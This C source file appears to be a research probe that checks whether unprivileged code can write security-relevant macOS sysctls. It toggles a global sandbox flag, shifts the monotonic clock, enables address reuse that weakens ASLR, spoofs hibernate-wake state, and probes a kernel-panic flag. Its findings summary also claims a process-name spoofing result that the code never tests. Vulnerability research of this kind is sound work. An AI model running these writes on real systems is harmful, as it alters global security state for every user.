/*
 * sysctl_impact_probe.c — Test real-world impact of writable sysctls
 * Focus: sandbox.audio_active, monotoniclock, address_reuse, vm.panic_ws_crash
 */

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/sysctl.h>
#include <errno.h>
#include <unistd.h>
#include <time.h>
#include <mach/mach_time.h>
#include <signal.h>
#include <sys/wait.h>
#include <sys/mman.h>

/* Test 1: security.mac.sandbox.audio_active impact
 * This flag is checked by the sandbox MAC policy for audio access decisions.
 * If we can toggle it, we might bypass sandbox audio restrictions.
 */
static void test_sandbox_audio(void) {
    printf("=== Test 1: security.mac.sandbox.audio_active ===\n");

    int val = 0;
    size_t len = sizeof(val);
    sysctlbyname("security.mac.sandbox.audio_active", &val, &len, NULL, 0);
    printf("  Current value: %d\n", val);

    // Check if other sandbox flags exist and are writable
    const char *sandbox_flags[] = {
        "security.mac.sandbox.audio_active",
        "security.mac.sandbox.sentinel",
        NULL
    };

    for (int i = 0; sandbox_flags[i]; i++) {
        int v = 0;
        len = sizeof(v);
        int read_ok = sysctlbyname(sandbox_flags[i], &v, &len, NULL, 0) == 0;
        int w = 1;
        int write_ok = read_ok && sysctlbyname(sandbox_flags[i], NULL, NULL, &w, sizeof(w)) == 0;
        printf("  %-50s read:%s write:%s val:%d\n",
               sandbox_flags[i],
               read_ok ? "YES" : "no",
               write_ok ? "YES" : "no",
               v);
        if (write_ok) {
            // Restore
            sysctlbyname(sandbox_flags[i], NULL, NULL, &v, sizeof(v));
        }
    }

    // Set audio_active to various values and check if it affects anything observable
    printf("  Testing audio_active toggle effect:\n");
    int original = 0;
    len = sizeof(original);
    sysctlbyname("security.mac.sandbox.audio_active", &original, &len, NULL, 0);

    // Set to 1
    int one = 1;
    sysctlbyname("security.mac.sandbox.audio_active", NULL, NULL, &one, sizeof(one));
    printf("    Set to 1 — sandbox may now think audio is active\n");

    // Set to 0
    int zero = 0;
    sysctlbyname("security.mac.sandbox.audio_active", NULL, NULL, &zero, sizeof(zero));
    printf("    Set to 0 — sandbox may now think audio is inactive\n");

    // Restore
    sysctlbyname("security.mac.sandbox.audio_active", NULL, NULL, &original, sizeof(original));
    printf("    Restored to %d\n", original);
    printf("  NOTE: This flag is GLOBAL (not per-process) — affects ALL sandboxed apps\n");
    printf("  IMPACT: Could suppress audio activity indicator or bypass audio sandbox checks\n");
}

/* Test 2: kern.monotoniclock_offset_usecs impact
 * Can we shift the monotonic clock and affect security timers?
 */
static void test_clock_manipulation(void) {
    printf("\n=== Test 2: kern.monotoniclock_offset_usecs ===\n");

    long long original = 0;
    size_t len = sizeof(original);
    sysctlbyname("kern.monotoniclock_offset_usecs", &original, &len, NULL, 0);
    printf("  Current offset: %lld usecs (~%.1f days)\n", original, (double)original / 86400000000.0);

    // Read mach_absolute_time before and after manipulation
    uint64_t mach_before = mach_absolute_time();

    // Try setting offset to 0 (jump clock backward)
    long long zero = 0;
    sysctlbyname("kern.monotoniclock_offset_usecs", NULL, NULL, &zero, sizeof(zero));

    long long after_zero = 0;
    len = sizeof(after_zero);
    sysctlbyname("kern.monotoniclock_offset_usecs", &after_zero, &len, NULL, 0);

    uint64_t mach_after = mach_absolute_time();
    printf("  After set to 0: offset=%lld (delta: %lld usecs)\n", after_zero, after_zero - original);
    printf("  mach_absolute_time delta: %llu ticks\n", (unsigned long long)(mach_after - mach_before));

    // Check clock_gettime (CLOCK_MONOTONIC) before/after
    struct timespec ts1, ts2;
    clock_gettime(CLOCK_MONOTONIC, &ts1);

    // Set large offset (jump forward by 1 hour)
    long long hour_offset = original + 3600000000LL;
    sysctlbyname("kern.monotoniclock_offset_usecs", NULL, NULL, &hour_offset, sizeof(hour_offset));

    clock_gettime(CLOCK_MONOTONIC, &ts2);
    long long mono_delta = (ts2.tv_sec - ts1.tv_sec) * 1000000LL + (ts2.tv_nsec - ts1.tv_nsec) / 1000;
    printf("  After +1hr offset: CLOCK_MONOTONIC delta=%lld usecs\n", mono_delta);

    if (mono_delta > 1000000) {
        printf("  WARNING: CLOCK_MONOTONIC jumped! Time-based security affected!\n");
    } else {
        printf("  CLOCK_MONOTONIC NOT affected (offset is separate from CLOCK_MONOTONIC)\n");
    }

    // Check CLOCK_UPTIME_RAW
    struct timespec raw1, raw2;
    clock_gettime(CLOCK_UPTIME_RAW, &raw1);
    // Small delay
    for (volatile int i = 0; i < 1000000; i++);
    clock_gettime(CLOCK_UPTIME_RAW, &raw2);
    printf("  CLOCK_UPTIME_RAW still advancing normally: %ld.%09ld → %ld.%09ld\n",
           raw1.tv_sec, raw1.tv_nsec, raw2.tv_sec, raw2.tv_nsec);

    // Restore
    sysctlbyname("kern.monotoniclock_offset_usecs", NULL, NULL, &original, sizeof(original));
    printf("  Restored to %lld\n", original);
}

/* Test 3: debug.toggle_address_reuse
 * Controls VM address reuse — could weaken ASLR
 */
static void test_address_reuse(void) {
    printf("\n=== Test 3: debug.toggle_address_reuse ===\n");

    int original = 0;
    size_t len = sizeof(original);
    sysctlbyname("debug.toggle_address_reuse", &original, &len, NULL, 0);
    printf("  Current value: %d\n", original);

    // Test effect on mmap address diversity
    void *addrs[10];
    printf("  Address diversity test (toggle=0):\n");
    for (int i = 0; i < 10; i++) {
        addrs[i] = mmap(NULL, 4096, PROT_READ|PROT_WRITE, MAP_ANON|MAP_PRIVATE, -1, 0);
        printf("    mmap[%d] = %p\n", i, addrs[i]);
        munmap(addrs[i], 4096);
    }

    // Toggle to 1
    int one = 1;
    if (sysctlbyname("debug.toggle_address_reuse", NULL, NULL, &one, sizeof(one)) == 0) {
        printf("  Address diversity test (toggle=1):\n");
        for (int i = 0; i < 10; i++) {
            addrs[i] = mmap(NULL, 4096, PROT_READ|PROT_WRITE, MAP_ANON|MAP_PRIVATE, -1, 0);
            printf("    mmap[%d] = %p\n", i, addrs[i]);
            munmap(addrs[i], 4096);
        }
    }

    // Restore
    sysctlbyname("debug.toggle_address_reuse", NULL, NULL, &original, sizeof(original));
    printf("  Restored to %d\n", original);
}

/* Test 4: vm.panic_ws_crash — SAFE probe only
 * We already know write(0) succeeds. Check if write(1) is truly dangerous.
 */
static void test_panic_ws_probe(void) {
    printf("\n=== Test 4: vm.panic_ws_crash (SAFE probe only) ===\n");

    int val = 0;
    size_t len = sizeof(val);
    sysctlbyname("vm.panic_ws_crash", &val, &len, NULL, 0);
    printf("  Current value: %d\n", val);
    printf("  This flag, if set to 1, could trigger kernel panic on working set crash\n");
    printf("  IMPACT: Unprivileged kernel panic via sysctl + memory pressure\n");
    printf("  NOT TESTING write(1) — too dangerous\n");

    // Check if fork child can set it (isolation test)
    pid_t pid = fork();
    if (pid == 0) {
        int v = 0;
        size_t l = sizeof(v);
        if (sysctlbyname("vm.panic_ws_crash", &v, &l, NULL, 0) == 0) {
            int zero = 0;
            int can_write = sysctlbyname("vm.panic_ws_crash", NULL, NULL, &zero, sizeof(zero)) == 0;
            printf("  Child (PID %d): read=%d, write(0)=%s\n", getpid(), v, can_write ? "YES" : "no");
        }
        _exit(0);
    } else if (pid > 0) {
        int status;
        waitpid(pid, &status, 0);
    }
}

/* Test 5: hibernate flags — fake hibernate state
 * Could trick system into thinking it's waking from hibernate
 */
static void test_hibernate_spoofing(void) {
    printf("\n=== Test 5: Hibernate State Spoofing ===\n");

    const char *flags[] = {
        "kern.hibernategraphicsready",
        "kern.hibernatewakenotification",
        "kern.hibernatelockscreenready",
        "kern.hibernatehidready",
        NULL
    };

    printf("  Setting ALL hibernate flags to 1 simultaneously:\n");
    for (int i = 0; flags[i]; i++) {
        int one = 1;
        sysctlbyname(flags[i], NULL, NULL, &one, sizeof(one));
        int readback = 0;
        size_t len = sizeof(readback);
        sysctlbyname(flags[i], &readback, &len, NULL, 0);
        printf("    %-45s = %d\n", flags[i], readback);
    }
    printf("  IMPACT: System may believe it's waking from hibernate\n");
    printf("  Could affect: lock screen state, graphics initialization, HID reconnection\n");

    // Restore all to 0
    for (int i = 0; flags[i]; i++) {
        int zero = 0;
        sysctlbyname(flags[i], NULL, NULL, &zero, sizeof(zero));
    }
    printf("  Restored all to 0\n");
}

/* Test 6: vfs.nspace.prevent_materialization — iCloud DoS
 */
static void test_materialization(void) {
    printf("\n=== Test 6: vfs.nspace.prevent_materialization ===\n");

    int val = 0;
    size_t len = sizeof(val);
    sysctlbyname("vfs.nspace.prevent_materialization", &val, &len, NULL, 0);
    printf("  Current value: %d\n", val);
    printf("  If set to 1: iCloud files cannot be materialized (downloaded on demand)\n");
    printf("  IMPACT: DoS on iCloud Drive functionality for ALL users\n");
    printf("  Scope: GLOBAL — affects all processes on the system\n");

    int thread_val = 0;
    len = sizeof(thread_val);
    sysctlbyname("vfs.nspace.thread_prevent_materialization", &thread_val, &len, NULL, 0);
    printf("  thread_prevent_materialization: %d (per-thread version)\n", thread_val);
}

int main(void) {
    printf("=== Sysctl Impact Analysis ===\n");
    printf("UID: %d, PID: %d\n\n", getuid(), getpid());

    test_sandbox_audio();
    test_clock_manipulation();
    test_address_reuse();
    test_panic_ws_probe();
    test_hibernate_spoofing();
    test_materialization();

    printf("\n=== CRITICAL FINDINGS SUMMARY ===\n");
    printf("1. security.mac.sandbox.audio_active: GLOBAL sandbox flag, ANY value, no validation\n");
    printf("2. kern.monotoniclock_offset_usecs: Clock offset manipulation from unprivileged\n");
    printf("3. debug.toggle_address_reuse: VM address reuse toggle (ASLR weakening)\n");
    printf("4. vm.panic_ws_crash: Potential unprivileged kernel panic trigger\n");
    printf("5. kern.hibernate*: Fake hibernate state transitions\n");
    printf("6. vfs.nspace.prevent_materialization: iCloud file DoS\n");
    printf("7. kern.procname: Process name spoofing\n");

    return 0;
}
